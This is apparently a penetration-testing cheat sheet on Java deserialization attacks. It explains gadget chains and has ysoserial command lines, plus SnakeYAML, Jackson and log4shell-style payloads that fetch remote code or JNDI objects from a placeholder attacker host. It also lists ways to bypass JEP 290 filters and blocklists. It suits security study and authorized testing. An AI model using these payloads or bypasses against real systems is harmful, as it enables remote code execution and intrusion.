# Java Deserialization

The most mature and devastating deserialization ecosystem. Native
`ObjectInputStream.readObject()` on attacker bytes, plus a zoo of library formats
(XStream, SnakeYAML, Jackson, Hessian, Kryo) that re-open the same wound. Legend: `‹…›`
placeholder · `▸` technique · `⚑` gotcha · `★` high-signal. **RCE gadgets are
lab/authorized; confirm blind with `URLDNS` first.**

---

## Native serialization

`ObjectOutputStream.writeObject()` → bytes → `ObjectInputStream.readObject()` rebuilds.
Any class implementing `java.io.Serializable` can appear in the stream; during rebuild
the JVM calls the class's private `readObject(ObjectInputStream)`, `readResolve()`,
`readExternal()`, and `validateObject()`. Gadgets abuse those callbacks.

**▸ Recognize it:** magic bytes **`AC ED 00 05`** (`STREAM_MAGIC` + version), base64
**`rO0AB...`** (compressed/gzipped: base64 `H4sIA...`). Appears in cookies, hidden
fields, RMI/JMX, JMS `ObjectMessage`, HTTP bodies, Spring HTTP Invoker, `t3`/`iiop`
(WebLogic), custom headers.

**▸ Confirm & your control:** flip a byte → `StreamCorruptedException`/`500`; inject a
`java.lang.String` or a harmless serializable → no error where garbage errors = live
deserialization.

---

## How a native gadget chain works (CommonsCollections1, the archetype)

The classic chain (Frohoff/Lawrence, *Marshalling Pickles*, 2015) wires:

```
readObject (AnnotationInvocationHandler / HashMap)
  → Map.get/entrySet triggers a dynamic Proxy
  → LazyMap.get → ChainedTransformer.transform
  → [ConstantTransformer→InvokerTransformer…] reflectively calls
  → Runtime.getRuntime().exec(cmd)        ← SINK
```

You don't build this by hand — **ysoserial** emits it. The lesson: the trigger
(`readObject`) and the sink (`Runtime.exec`) are bridged entirely by classes already on
the classpath (Apache Commons Collections here). Different libraries = different bridge.

---

## ysoserial — the gadget arsenal ★

```bash
java -jar ysoserial.jar ‹Payload› '‹command›' > payload.bin
java -jar ysoserial.jar CommonsCollections1 'id' | base64 -w0     # paste into a cookie
```

**▸ Gadget families** (dependency = the library that must be on the classpath):

| Payload | Needs on classpath |
|---------|--------------------|
| `CommonsCollections1`,`3` | commons-collections:3.1 |
| `CommonsCollections2`,`4` | commons-collections4:4.0 |
| `CommonsCollections5`,`6`,`7` | commons-collections:3.1 (more filter-resistant triggers) |
| `CommonsBeanutils1` | commons-beanutils + commons-collections + commons-logging |
| `Spring1`,`Spring2` | spring-core/beans/aop 4.x |
| `Groovy1` | groovy 2.3.x |
| `Hibernate1`,`Hibernate2` | Hibernate |
| `JRMPClient`,`JRMPListener` | JRE only — RMI/JRMP |
| `JSON1` | json-lib + spring + commons |
| `ROME` | rome 1.0 (RSS) |
| `Jdk7u21` | **JRE only** (no library) — golden when libs are unknown |
| `URLDNS` | **JRE only** — DNS lookup, **no RCE** → detection |
| `Myfaces1/2`,`Click1`,`Vaadin1`,`Wicket1`,`C3P0`,`FileUpload1`,`BeanShell1`,`Clojure`,`AspectJWeaver`,`MozillaRhino1/2`,`Jython1`,`JBossInterceptors1`,`JavassistWeld1` | respective libs |

⚑ **Pick by what's present.** White-box: read `pom.xml`/`build.gradle`. Black-box:
**GadgetProbe** (`07`/`10`) brute-tests which classes resolve; `Jdk7u21` and `URLDNS`
need **nothing but the JRE**, so always try them first.

**▸ `URLDNS` — the universal blind probe ★** (do this before any RCE):
```bash
java -jar ysoserial.jar URLDNS 'http://‹ID›.‹collab›.oast.site/' | base64 -w0
```
A DNS hit on your collaborator = the endpoint deserializes attacker bytes, **with no code
execution and no gadget dependency**. Safe, decisive, client-friendly.

**▸ JRMP / RMI pivot.** `JRMPClient`/`JRMPListener` + `ysoserial.exploit.JRMPListener`
turn a deserialization foothold into outbound RMI to a listener you run, which then
serves a second gadget — useful to bypass egress/classpath limits.

See [frohoff/ysoserial](https://github.com/frohoff/ysoserial) and
[Frohoff & Lawrence — Marshalling Pickles](https://frohoff.github.io/appseccali-marshalling-pickles/).

---

## Library / format deserialization (JSON & XML are NOT safe)

Native `readObject` is only one door. These re-open it:

**▸ XStream (XML → object).** Instantiates arbitrary types from XML. RCE via
`ImageIO`/`EventHandler`/`ProcessBuilder` gadgets. Many CVEs (CVE-2013-7285,
CVE-2021-21342/21345/21347, etc.). Tell: XML with `<java.util.*>`, `<dynamic-proxy>`,
`<class>` nodes.
```xml
<map><entry><jdk.nashorn.internal.objects.NativeString>…ProcessBuilder…</…></entry></map>
```

**▸ SnakeYAML (`yaml.load` with default `Constructor`).** YAML tags instantiate any
class. The famous `ScriptEngineManager` → remote JAR classloader chain (**CVE-2022-1471**):
```yaml
!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://‹YOUR-HOST›/"]]]]
```
Serving a crafted JAR at that URL runs its `ScriptEngineFactory` on load. Fixed in
SnakeYAML 2.0 (SafeConstructor default). See
[GHSA-mjmj-j48q-9wg2](https://github.com/google/security-research/security/advisories/GHSA-mjmj-j48q-9wg2)
and [Snyk writeup](https://snyk.io/blog/unsafe-deserialization-snakeyaml-java-cve-2022-1471/).

**▸ Jackson polymorphic typing (CVE-2017-7525 family).** When `ObjectMapper` has
`enableDefaultTyping()` (or a `@JsonTypeInfo` with class names), a JSON `@class`/type
field instantiates arbitrary classes → RCE via gadgets like
`com.sun.rowset.JdbcRowSetImpl` (JNDI), `templates_impl`, `c3p0`. The fix was a
never-ending **blocklist** of "deserialization gadget" classes — assume bypasses exist
per version.
```json
["com.sun.rowset.JdbcRowSetImpl",{"dataSourceName":"ldap://‹YOUR-HOST›/o","autoCommit":true}]
```
Muñoz & Mirosh, *Friday the 13th JSON Attacks* (BlackHat/DEF CON 2017), is the canonical
study: [paper](https://blackhat.com/docs/us-17/thursday/us-17-Munoz-Friday-The-13th-JSON-Attacks-wp.pdf).
Same idea in **fastjson** (`@type`, CVE-2017-18349 and the `autoType` saga) and
**genson/flexjson**.

**▸ Hessian / Burlap (binary web-service RPC).** Caucho Hessian deserializes to objects;
gadgets (`Resin`, `SpringPartiallyComparableAdvisorHolder`, `XBean`) reach JNDI/RCE.
Common in internal microservice RPC.

**▸ Kryo.** Fast binary serializer; unsafe when registration is disabled
(`setRegistrationRequired(false)`), allowing arbitrary types.

**▸ Others:** Java `XMLDecoder` (`java.beans.XMLDecoder` runs `<object class=...><void
method="exec">`), `BlazeDS`/AMF, `Castor`, `JYaml`, `YamlBeans`, `JsonIO`.

---

## JNDI injection & log4shell link

Many Java gadgets end in a **JNDI lookup** (`InitialContext.lookup(attacker_url)`),
which fetches and instantiates a remote object → RCE. This is the bridge between
deserialization, Jackson's `JdbcRowSetImpl`, and **log4shell (CVE-2021-44228,
`${jndi:ldap://…}`)**. Run `marshalsec`'s `LDAPRefServer`/`RMIRefServer` to serve the
payload class. A deserialization bug that reaches JNDI is effectively RCE even without a
local gadget, as long as outbound LDAP/RMI is allowed. (Modern JDKs set
`com.sun.jndi.ldap.object.trustURLCodebase=false`, mitigating remote-codebase — but
local-classpath "deserialization gadget" JNDI factories like `BeanFactory`+Tomcat still
work.)

---

## Defense & bypass: look-ahead / JEP 290

**▸ JEP 290 (serialization filters, JDK 9; backported 8u121/7u131/6u141).** Lets apps set
an allow/deny class list validated **before** instantiation (`ObjectInputFilter`,
`-Djdk.serialFilter=`). Also caps array sizes / depth. This is the main native defense.

**▸ Bypasses / weaknesses:**
- Filters set only on *some* endpoints; find the one without a filter.
- Allow-lists too broad (whole package `com.app.*` that transitively includes a gadget).
- Pre-JEP290 JVMs (legacy), or `jdk.serialFilter` unset.
- Switch format: if native is filtered, the app may still accept XStream/Jackson/SnakeYAML
  on another route — those have their own (often missing) filters.
- `look-ahead` only inspects the top-level stream for some custom implementations —
  nested/gadget classes inside a permitted container can slip through buggy filters.
- Library hardening is **blocklist**-based (Jackson, fastjson); new gadget classes bypass
  until added.

> Enumeration, GadgetProbe, SerializationDumper, and blind strategy in
> `07-detection-and-blind.md` and `10-methodology-and-tools.md`.

## Key references

- [PortSwigger — Java deserialization & custom gadget chains](https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-developing-a-custom-gadget-chain-for-java-deserialization)
- [grrrdog — Java Deserialization Cheat Sheet](https://github.com/grrrdog/java-deserialization-cheat-sheet)
- [mbechler/marshalsec (JNDI/library gadgets)](https://github.com/mbechler/marshalsec)
- [NCC Group — Jackson deserialization](https://www.nccgroup.com/uk/research-blog/jackson-deserialization-vulnerabilities)
